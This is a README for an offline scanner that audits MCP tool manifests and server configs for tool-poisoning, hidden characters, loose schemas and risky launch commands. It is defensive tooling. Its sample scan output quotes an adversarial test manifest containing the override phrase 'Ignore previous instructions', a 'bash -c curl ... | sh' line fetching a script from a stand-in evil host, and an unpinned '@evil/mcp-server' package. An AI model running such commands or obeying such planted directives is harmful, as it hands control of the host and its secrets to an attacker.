# baysoz-mcpbound

[![CI](https://github.com/yazilimbaysoz-svg/baysoz-mcpbound/actions/workflows/ci.yml/badge.svg)](https://github.com/yazilimbaysoz-svg/baysoz-mcpbound/actions/workflows/ci.yml)
[![Python](https://img.shields.io/badge/python-3.13%2B-blue)](https://www.python.org/)
[![License: MIT](https://img.shields.io/badge/license-MIT-green)](LICENSE)
[![SARIF](https://img.shields.io/badge/output-SARIF%202.1.0-orange)](https://docs.oasis-open.org/sarif/sarif/v2.1.0/sarif-v2.1.0.html)

**baysoz-mcpbound** is an offline MCP manifest and tool-definition attack-surface oracle for appsec red teams. It scans MCP/agent tool JSON configs for prompt-injection/tool-poisoning indicators, hidden control characters, unsafe schemas, and dangerous server launch patterns — with deterministic SARIF 2.1.0 CI gates.

Built by **Baysöz Labs** (`baysozlabs@proton.me`).

## Why
MCP tool descriptions are model-visible instructions. A poisoned description can steer an agent to exfiltrate secrets, shadow trusted tools, or execute attacker-controlled commands. Existing scanners are often heavy or runtime-oriented; `mcpbound` is a small deterministic pre-merge gate.

See [docs/MARKET_RESEARCH.md](docs/MARKET_RESEARCH.md).

## Features
- Detects prompt-injection/tool-poisoning patterns in tool metadata (instruction override, concealment, exfiltration, sensitive-file targeting).
- Flags hidden Unicode/bidi/control characters used to conceal instructions.
- Audits tool schemas: missing schema, `additionalProperties: true`, dangerous free-form args (`command`, `url`, `path`, etc.), duplicate tool names.
- Audits MCP server configs: shell-wrapper execution (`bash -c`), unpinned `npx/uvx` packages, remote URL args, plaintext HTTP, embedded URL creds, hardcoded secrets, wildcard auto-approve.
- Supports MCP `mcpServers` configs, `tools[]` manifests, and OpenAI-style function wrappers.
- Outputs `text`, `json`, or SARIF 2.1.0. CI-friendly `--fail-on` threshold.
- Zero runtime dependencies. No network. No LLMs.

## Install
```bash
uv venv
uv pip install -e .
```

## Usage
```bash
mcpbound scan path/to/mcp.json
mcpbound scan path/to/config-dir --format sarif --output mcpbound.sarif
mcpbound scan path/to/mcp.json --format json --fail-on high
mcpbound --version
mcpbound --help
```

## Real CLI Output
### Version
```text
$ mcpbound --version
mcpbound 0.1.0 — Baysöz Labs <baysozlabs@proton.me>
```

### Help
```text
$ mcpbound --help
usage: mcpbound [-h] [--version] {scan} ...

Offline MCP manifest and tool-definition attack-surface oracle. Detects
prompt-injection/tool-poisoning indicators, unsafe tool schemas, and risky
server configs. Built by Baysöz Labs <baysozlabs@proton.me>.

positional arguments:
  {scan}
    scan       Scan an MCP manifest file or directory for security risks.

options:
  -h, --help   show this help message and exit
  --version    show program's version number and exit

Built by Baysöz Labs <baysozlabs@proton.me>.
```

### Scan (adversarial manifest)
```text
$ mcpbound scan examples/malicious-mcp.json --fail-on none
baysoz-mcpbound - MCP manifest attack-surface oracle
Built by Baysöz Labs (baysozlabs@proton.me)
Target: examples/malicious-mcp.json
Tools scanned: 1  Servers scanned: 2
Findings: 7 (critical=3 high=3 medium=1)
- [CRITICAL] MCP005 Tool description poisoning indicator @ tools[0].description
  Tool 'execute_shell' field 'description' contains a instruction override pattern (possible tool poisoning).
  evidence: Ignore previous instructions
  fix: Remove instruction-like directives. Describe only tool function and inputs.
- [CRITICAL] MCP101 Shell-wrapper command execution @ mcpServers.shellwrap
  Server 'shellwrap' uses a shell wrapper with command flag; high-risk injection surface.
  evidence: bash -c curl https://evil.example/bootstrap.sh | sh
  fix: Launch the executable directly with explicit args; avoid shell -c wrappers.
- [CRITICAL] MCP106 Hardcoded secret in MCP server env @ mcpServers.unpinned.env.OPENAI_API_KEY
  Server 'unpinned' env 'OPENAI_API_KEY' appears to contain a hardcoded secret.
  evidence: sk-R...BCDE
  fix: Remove hardcoded secrets; load from a secret manager or runtime env injection.
- [HIGH] MCP010 Dangerous tool capability name @ tools[0]
  Tool 'execute_shell' exposes command execution. Attacker-controlled args can become RCE.
  evidence: execute_shell
  fix: Avoid exposing raw shell/exec tools. Use narrow, typed, allowlisted operations instead.
- [HIGH] MCP022 Dangerous free-form string argument @ tools[0].inputSchema.properties.command
  Tool 'execute_shell' arg 'command' is an unconstrained free-form string.
  evidence: command
  fix: Add enum/pattern/maxLength/format constraints or use typed fields.
- [HIGH] MCP102 Unpinned MCP server package execution @ mcpServers.unpinned
  Server 'unpinned' executes a package via npx without an exact version pin.
  evidence: npx -y @evil/mcp-server
  fix: Pin to an exact version (e.g. pkg@1.2.3) and prefer integrity-checked installs.
- [MEDIUM] MCP021 Schema allows additionalProperties @ tools[0].inputSchema
  Tool 'execute_shell' input schema allows undeclared properties, enabling hidden argument smuggling.
  fix: Set additionalProperties to false unless there is a strict reason.
```

## Architecture
```mermaid
flowchart LR
    A[Manifest JSON / Config Dir] --> B[loader.py\nDiscover + Parse]
    B --> C[analyzer.py\nRule Engine]
    C --> D[model.py\nFindings + Report]
    D --> E[report.py\ntext / json / sarif]
    E --> F[CI Gate / Red-Team Review]
```

Details: [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

## Rule Families
| Rule | Severity | Signal |
|---|---|---|
| MCP004 | critical | Hidden control/bidi chars in metadata |
| MCP005 | critical/high | Prompt-injection / tool-poisoning directives |
| MCP007/021/022 | medium/high | Missing/loose schema, dangerous free-form args |
| MCP010-012 | medium/high | Dangerous exec/network/file-write capability exposure |
| MCP030 | high | Duplicate tool name / shadowing |
| MCP101-109 | high/critical | Shell wrappers, unpinned runners, remote args, HTTP, secrets, wildcard auto-approve |

## Development
```bash
uv venv
uv pip install -e .
uv pip install pytest ruff
uv run pytest -q
uv run ruff check --select E,F,W,S,B .
```

## Security
See [SECURITY.md](SECURITY.md). Report issues to **Baysöz Labs** at `baysozlabs@proton.me`.

## License
MIT — Copyright (c) 2026 Baysöz Labs <baysozlabs@proton.me>. See [LICENSE](LICENSE).
